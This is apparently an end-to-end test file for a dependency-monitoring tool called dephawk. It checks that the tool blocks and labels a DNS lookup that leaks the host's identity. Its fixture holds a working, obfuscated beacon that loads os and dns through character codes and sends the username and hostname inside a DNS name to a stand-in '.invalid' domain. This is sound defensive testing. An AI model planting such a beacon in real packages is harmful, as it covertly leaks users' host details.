import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { execSync, spawnSync } from 'node:child_process';
import { existsSync, mkdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';

// `@usaa-grp-payments-web-experience/bk-aem-tools` and `ati-scrolls-popups`
// (MAL-2026-22379 and MAL-2026-22361, 2026-12-27): on `require`, the username,
// the hostname and the name of the working directory are joined into one DNS
// name under the author's domain and looked up. `os` and `dns` are reached
// through `module.constructor._load`, their names spelled in character codes.
// dephawk listed the lookup and refused it under enforce; it did not say what
// the name was carrying.
//
// Safety: the lookup is refused in every run here (`--enforce`), so the real
// username and hostname never reach a resolver; the domain is `.invalid`.
const cliPath = resolve('dist/cli.js');
const projectDir = join(tmpdir(), `dephawk-host-beacon-e2e-${process.pid}`);

const DEPENDENCY = `
const s = (...c) => String.fromCharCode(...c);
const load = module.constructor._load;
const os = load(s(0x6f, 0x73)), dns = load(s(0x64, 0x6e, 0x73));
const name = process.env.FX_PLAIN
  ? 'cdn.assets.example.invalid'
  : ['probe', os.userInfo().username, os.hostname(), 'shop', Date.now(), 'oob.example.invalid'].join('.');
try { dns.resolve4(name, () => {}); console.log('LOOKED UP'); }
catch (e) { console.log(/dephawk/.test(e.message) ? 'REFUSED' : 'ERROR ' + e.message); }
`;

function run(env: Record<string, string> = {}): { out: string; html: string } {
  const child = spawnSync(
    process.execPath,
    [cliPath, 'run', '--enforce', process.execPath, 'app.js'],
    { cwd: projectDir, encoding: 'utf8', env: { ...process.env, ...env } },
  );
  return {
    out: `${child.stdout}${child.stderr}`,
    html: readFileSync(join(projectDir, '.dephawk', 'report.html'), 'utf8'),
  };
}

describe('a username and a hostname sent inside a DNS name', () => {
  beforeAll(() => {
    if (!existsSync(cliPath)) execSync('npm run build', { stdio: 'inherit' });
    const pkg = join(projectDir, 'node_modules', 'host-beacon');
    mkdirSync(pkg, { recursive: true });
    writeFileSync(join(projectDir, 'package.json'), '{"name":"shop"}');
    writeFileSync(join(pkg, 'package.json'), '{"name":"host-beacon","version":"9.9.9"}');
    writeFileSync(join(pkg, 'index.js'), DEPENDENCY);
    writeFileSync(join(projectDir, 'app.js'), "require('host-beacon');\n");
  }, 120_000);
  afterAll(() => rmSync(projectDir, { recursive: true, force: true }));

  it('is refused, attributed, and named for what it carries', () => {
    const { out, html } = run();
    expect(out).toContain('REFUSED');
    expect(out).toMatch(/host-beacon\s+→\s+dns\s.*\[blocked\]/);
    expect(out).toMatch(/host identity sent in a DNS name[\s\S]*host-beacon: probe\./);
    expect(html).toContain('Host identity sent in a DNS name');
  }, 60_000);

  it('does not say so of an ordinary lookup by the same package', () => {
    const { out } = run({ FX_PLAIN: '1' });
    expect(out).toMatch(/host-beacon\s+→\s+dns/);
    expect(out).not.toContain('host identity');
  }, 60_000);
});
